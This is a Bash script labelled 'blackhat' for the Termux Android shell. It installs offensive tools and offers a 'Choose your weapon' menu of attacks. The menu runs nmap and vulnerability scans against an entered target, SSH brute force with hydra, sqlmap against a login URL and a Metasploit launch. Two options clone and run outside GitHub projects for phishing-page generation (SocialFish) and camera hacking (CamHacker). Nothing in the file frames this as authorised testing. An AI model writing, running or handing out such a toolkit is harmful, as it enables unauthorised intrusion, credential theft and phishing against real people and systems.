#!/bin/bash
# blackhat
echo "======================================"
echo "     tool"
echo "     termux"
echo "======================================"

# Update & install basics
setup() {
    pkg update -y && pkg upgrade -y
    pkg install -y git python python2 ruby php curl wget nmap hydra metasploit sqlmap
    echo "Core tools installed. Ready."
}

menu() {
    echo "1) Info gather"
    echo "2) Port Scanner + Vuln Scan"
    echo "3) Brute Force"
    echo "4) SQL Injection Tool"
    echo "5) Phishing Page Generator"
    echo "6) Metasploit Quick Launch"
    echo "7) Install More tools"
    echo "8) Exit"
    read -p "Choose your weapon: " choice

    case $choice in
        1)
            read -p "Enter target domain/IP: " target
            whois $target
            nmap -sV $target
            ;;
        2)
            read -p "Enter target: " target
            nmap -A -T4 $target
            ;;
        3)
            read -p "Enter target IP: " ip
            read -p "Enter username list path (or default): " user
            hydra -L $user -P /sdcard/pass.txt $ip ssh
            ;;
        4)
            sqlmap -u "http://target.com/login" --dbs --batch
            ;;
        5)
            git clone https://github.com/UndeadSec/SocialFish.git
            cd SocialFish && python2 SocialFish.py
            ;;
        6)
            msfconsole
            ;;
        7)
            pkg install -y python
            git clone https://github.com/Daxxtropezz/CamHacker.git
            echo "more tool installed"
            ;;
        8) exit 0 ;;
        *) echo "Invalid choice try again." ;;
    esac
}

setup
while true; do
    menu
done
